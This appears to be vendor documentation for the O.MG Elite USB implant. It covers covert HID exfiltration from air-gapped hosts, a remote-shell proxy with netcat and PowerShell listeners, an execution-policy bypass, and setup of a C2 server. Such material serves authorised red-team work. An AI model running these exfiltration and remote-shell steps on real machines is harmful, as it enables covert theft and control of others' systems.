# Elite Early Access #
This page contains status and instructions for the Elite features. All of these features require that you flash v3, which can be selected in the Web Flasher. Discussion, testing, and latest info around these features will happen inside the #beta-firmware-testing channel on our [discord](https://hak5.org/discord). 

- Elite Features:
  * [Partition Editor](#partition-editor) (increase payload slot count/size) 
  * [HIDX Stealth Link](#hidx-stealth-link)
    - [Covert Exfiltration To Flash](#covert-exfiltration-to-flash)
    - [Covert Proxy](#covert-proxy) (ex: remote shell)
  * [C2](#c2)

# Partition Editor #
The Partition Editor allows you to re-allocate flash storage space to whichever features you expect to use most, and is available on every Plus and Elite device.
Note: the partition editor will erase and re-create any stored data on your device.

To access the Partition Editor, go to the [Settings] -> [General] menu, and click on the Partition Editor button.

This will let you choose the number of Payload Slots and their Size. Any remainder is allocated to the Keylogger.
The default layout is 7 Slots, and Medium Size.

If you wish to save larger payloads, simply increase the Size.

When you apply the change, your device will apply the new values and reboot.

# HIDX Stealth Link #
HIDX Stealth Link allows remote access & exfiltration of loot even on Air Gapped machines. And it works without a network interface or external drive shown to the target host. It is accomplished over a covert USB HID channel. 
Select which mode you would like to explore: 
    - [Covert Exfiltration To Flash](#covert-exfiltration-to-flash)
    - [Covert Proxy](#covert-proxy) (ex: remote shell)

## Covert Exfiltration To Flash
Using the USB control channel to accept data from the target host, the O.MG Elite device will write the received data to its internal storage.
Received data can be stored onto the OMG device itself or you can use the OMG device as a proxy to relay received information to a waiting listener.

To configure HIDX - Covert Exfil, you have to browse your OMG devices web interface: 
### HIDX to File
- For storing exfiltrated data on your OMG device, use the WebUI to run the partition editor, under [SETTINGS] -> [GENERAL] -> [PARTITION EDITOR] and choose a file size for the "hidxfile". 

![HIDX partition](https://imgur.com/VRvOXqc.png)

Then navigate to the SETTINGS' NET tab, scroll down to the bottom and enable "HIDX file".

![HIDX file](https://imgur.com/cM7S9Qp.png)

Exfiltrated data will now be saved onto the OMG devices flash storage and can be retreived via the [Download HIDX File] button.


## Covert-Exfiltration in Action ##
After you have configured HIDX to your need, exfiltrating data is easy and straight forward:
- **Linux**: If your target is a Linux host, exfiltrating data is as easy as piping output to the OMG device. Depending on the distro, elevated privileges may be required. After inserting the OMG device, you have to identify the endpoint: ```dmesg|grep hidraw|grep hiddev|grep input2|tail -n1|awk -F ',' '{print $2}'|awk -F ':' '{print $1}'```. Depending on the output, exfiltration is as easy as piping the output to the defined endpoint: ```echo output > /dev/hidraw3```.
- **Windows**: If your target is a Windows host, exfiltration can be performed by importing the HIDXExfil POC via powershell, which can be downloaded [here](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/powershell). Afterwards you can exfiltrate data by piping output to the function: ```whoami | HIDXExfil```. For more advanced usage, refer to the POCs' description. 


## Covert Proxy
Using the USB control channel to accept data from the target host, the O.MG Elite device will relay the data over it's wifi radio to a connected "Catcher" server. This can be operated to allow the "catcher" to transfer data to/from the target host. 

A great example of this is to use this proxy for remote shell access. Right now as part of Early Access, Linux and Windows systems are supported as part of our reference implementations. Other operating systems might be coming later, however any operating system that supports raw HID access from the operating can be supported. 

Please note due to limitations of the USB Specification, the maximum size of a packet sent over the Air Gap Comms system is 64 bytes at this time. Keep below that size to ensure you do not cause a reset on the USB Bus. The real world transfer speed will depend heavily on the target host, the specific proxy tooling, and the ongoing progress of our firmware. 

### Configure HIDX for proxy 
If you want to use the OMG device as a proxy for exfiltrated data, open up [SETTINGS] and navigate to the bottom of the [NET] tab. Configure HIDX with an IP-address and port the OMG device can connect to and start "HIDX TCP" by toggleing the switch. For the best experience, you may want to enable HIDX on boot aswell.

![HIDX menu](https://imgur.com/fxaRJqF.png)

Afterwards, data can be received via the listening host. Any language or tool that supports a listening TCP socket can be used with the OMG device. The easiest example is utilizing nc (netcat) to create a persistent listener to receive the relayed data: ```nc -kvl 0.0.0.0 1234```

### Windows ###

A bidirectional, powershell like connection can be achieved using the [`win-hidshell.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidshell.ps1) in combination with our [`Universal Python listener`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py).

First of all you need to configure your HIDX settings. Open up [SETTINGS] and navigate to the bottom of the [NET] tab. Configure HIDX with an IP-address and port the OMG device can connect to and start "HIDX TCP" by toggleing the switch. For the best experience, you may want to enable HIDX on boot aswell.

![HIDX menu](https://imgur.com/fxaRJqF.png)

#### Creating the Destination Listener  ####

Any language or tool that supports a listening TCP socket can be used with the OMG Air Gap Comms. Due to certain limitations and for the best experience, our [`Universal Python listener`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py) is highly recommended.

Afterwards you can start the python listener on your receiving host with the port you defined above. This will create a network connection between your host and the OMG Elite device: `python3 universal-hidxcli.py <host> <port>`

![Py listener](https://imgur.com/MAuYxAn.png)

_The message above refers to the O.MG device successfully connecting to the python listener_

#### Identifying the endpoint ####

When plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification. 

After importing the powershell PoC, `import-module .\win-hidshell.ps1`, the OMG device can be defined simply via the `VendorID` and `ProductID` parameters: `HIDXshell -VendorID D3C0 -ProductID D34D`. When not defined, the PoC uses the default values of the OMG device (D3C0&D3C0).
The system should now be ready to receive commands.

_You may need to allow the execution of scripts via the Execution Policy. The easiest way is to start powershell with the parameter `-executionpolicy bypass`_

![HIDXhell powershell](https://imgur.com/LGyVCHs.png)

#### Remote Shell in Action ####

If everything went successful, Powershell commands and syntax can now be used to interact with the system remotely. The execution of wrong or non existent commands can cause the PoC to abort, in such case, the PoC needs to be executed again.

![Py execution](https://imgur.com/WLg9WvA.png)

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._

### Linux ###

#### Identifying the endpoint ####

After plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification and can be used to automate the process. These instructions demonstrate how to manually identify the device.

On Linux you can run the `dmesg` command to identify which HID Device:
![HID Device Mapping](https://i.imgur.com/fUlsnck.png)
OMG Elite devices come with three HID endpoints, the HID endpoint you want to pick the last device listed in the logs. In this example _0003:D3C0:D34d.033_ identifies as raw HID device `hidraw3`. Make sure to identify which device it is as different targets may have existing raw HID devices. 

For these examples, we will be using `/dev/hidraw3`. 

#### Creating the Destination Listener  ####

Any language or tool that supports a listening TCP socket can be used with the OMG Air Gap Comms. The easiest example is utilizing `nc` (netcat) to create a persistent listener to get and send traffic.

First of all you need to configure your HIDX settings. Open up [SETTINGS] and navigate to the bottom of the [NET] tab. Configure HIDX with an IP-address and port the OMG device can connect to and start "HIDX TCP" by toggleing the switch. For the best experience, you may want to enable HIDX on boot aswell.

![HIDX menu](https://imgur.com/fxaRJqF.png)

_Keep in mind: The address and port you defined for HIDX need to be reachable via your OMG device._

On the destination host for a simple listener you can do the following

```bash
nc -kvl 0.0.0.0 1234
```
(Note, `ncat` provides additional features such as showing source IP connection)

More advanced connections can be possible utilizing custom tooling in the language of your choice and you can even design a custom (ascii) protocol for target and destination to communicate over. More advanced examples may be available in the [`tools/HIDX`](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX) folder of the GitHub Firmware Repository.

#### Air Gap Host Comms in Action ####

A proof of concept is provided in the [`tools/HIDX`](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX) folder which provides an example of how to establish a bi-directional connection. Using the example code `hidhostpoc.py` you can create a bi-directional connection allowing full access into a host not connected to the same network as yourself. 

To launch you need python3, no other dependencies are required at this time. Run the following command with the appropriate hid endpoint.  

```bash
python3 hidhostpoc.py /dev/hidraw3
```
When running `hidhostpoc.py` without any endpoint defined, it tries to use the correct one automatically.
You should see the following a output if successful:
```
Ready
In Listener
Running...
```
From there on your target host:
[args: keep alive, verbose, listen]
```bash
nc -kvl 0.0.0.0 1234`
Listening on 0.0.0.0 1234
```
Wait for the OMG Device to connect you will see:
```
Connection received on 0 34132
```
Where `34132` is a random ephimeral port. Once the OMG Device is connected you can run commands, you may need to hit enter twice to ensure command is sent. 

# C2 #
Control your O.MG Devices from anywhere. Control a fleet of them if you need!

The latest Web UI on O.MG Devices have proven to be extremely powerful while also being very easy to use. But it requires that you connect your controlling device to the O.MG Device’s webserver. (either over an Access Point created by the O.MG Device, or on an existing wifi network where the O.MG Device is connected to). With C2, the O.MG Device can be configured to connect out to a C2 server. Your controlling device will then communicate directly with the C2 server, allowing you to control your O.MG Device from anywhere.
The O.MG C2 Server is available as a Stand-Alone Beta, and will later be added to Hak5's CloudC2 Server.

## Overview C2 ##
The O.MG C2 Server acts as an asynchronous relay, where the AdminUI will leave commands for the O.MG Elite device to later retrieve on its next poll, where it will also respond with the command output.

This means that traffic is **NOT** real-time as you may be familiar with from StandAlone mode. Messages will process as fast or as slow as you configure under the Poll Intervals, explained in greater detail below.

While data is sent over HTTP, it is encrypted using MonoCypher. This was chosen to ensure the data would be encrypted, while also more likely to work within networks that may contain packet inspection or content filtering. After all, the traffic will appear inspectable.

You should ideally restrict C2Admin to a private network, and only open C2Server to the public internet. You can do this via a firewall rule, Nginx reverse proxy, etc.

### Requirements ###
- To run the O.MG C2 Server, you will need **python3** installed on your computer. See: https://www.python.org/downloads/
- You may also need to install **pymonocypher** via pip. To do that, you can run the following command: ```pip3 install pymonocypher```

## Instructions ##
- Download the c2server folder from our GitHub O.MG-Firmware Repo: https://github.com/O-MG/O.MG-Firmware/beta/c2server. (_Note where you've downloaded it, and where you wish to run from._)

- Open your Terminal, navigate to the downloaded c2server folder (_probably: ~/Downloads/c2server_) And then run the following command to provision a new O.MG Elite Device: ```python3 c2server.py provision```
  - **cableName** = An alias for you to easily identify diffrent devices. 
  - **slowInterval** = How often the O.MG Device should connect to C2Server to see if there are any queued commands waiting to run. Time is measured in Seconds between 1 and 2600000 (approx: 1 month). 
  - **fastInterval** = How often the O.MG Device should connect to the C2Server to continue executing queued commands when data is waiting. Time is measured in Seconds between 1 and 600 (10 minutes). 
  - **connectInterval** = How often the O.MG Device should connect to the C2Server to try completing provisioning. Time is measured in Seconds between 1 and 2600000 (approx: 1 month).

Example: ```python3 ./c2server.py provision cableOne 60 1 600```
This example will run a normal polling check every 60 seconds, and then on the next check, if there is data waiting, will check in every second until the backlog has been cleared. If unable to connect to the C2 Server, it will back off for 10 minutes and then try again.
You will be given a Provision-File, which will look something like this:

![C2 provision](https://i.imgur.com/L86W9kX.png)

Copy the content without including the header, so your configuration string will look like this:
```host_pk = 02b81b0ebc514c3d6d6236c6c3d4e8bdfa72c2fd64bd4e7c4d281d69d6b88e6d,host_url = 192.168.50.107,host_port = 8000,host_path = "",client_id = 894703,client_sk = 9f68355f14968d70bdcda1be6a14e72cf8a9c66782bdbf3fadf70a44819a3f92,poll_rate = 30,fast_rate = 5```

The given Provision-String needs to be copy/pasted into the Cable's WebUI under [SETTINGS] -> [NET] -> C2 Config

![C2 config](https://i.imgur.com/ImsCzt2.png)

Press the [Change Settings] button to Apply.

If you have multiple devices you wish to provision at once, you can append them to the provision command. Example: ```python3 ./c2server.py provision cableOne 60 2 60 cableTwo 30 5 300 cableThree 15 15 600```

Once you have completed provisioning, start the server via the command: ```python3 ./c2server.py```

![C2 start](https://i.imgur.com/vNpxAXY.png)

Default Ports: C2Server: 8000 C2Admin: 8080

Once the server is running, just open your browser and connect to your bound IP Address at port 8080. Example: http://192.168.1.107:8080/

## User Interface ## 
In general, the user interface matches the frontend of the OMG Elite device like you already know it. The main differences are the [Queue] tab as also the device selection.

In the Top-Left of the Header Bar, you are able to select the device you want to control. The name of the device you are currently in control of acts as a button. When pressed, it will let you select which provisioned device you wish to administer.

![C2 device_select](https://i.imgur.com/uRiYxT6.png)

The other main difference is the [Queue] tab. Selecting this tab allows you to send commands directly, checking the command queue and different C2 specfic options.

![C2 queuetab](https://i.imgur.com/IesEl8v.png)

Otherwise, the C2 Frontend behaves pretty much the same like it does on the OMG Elite device.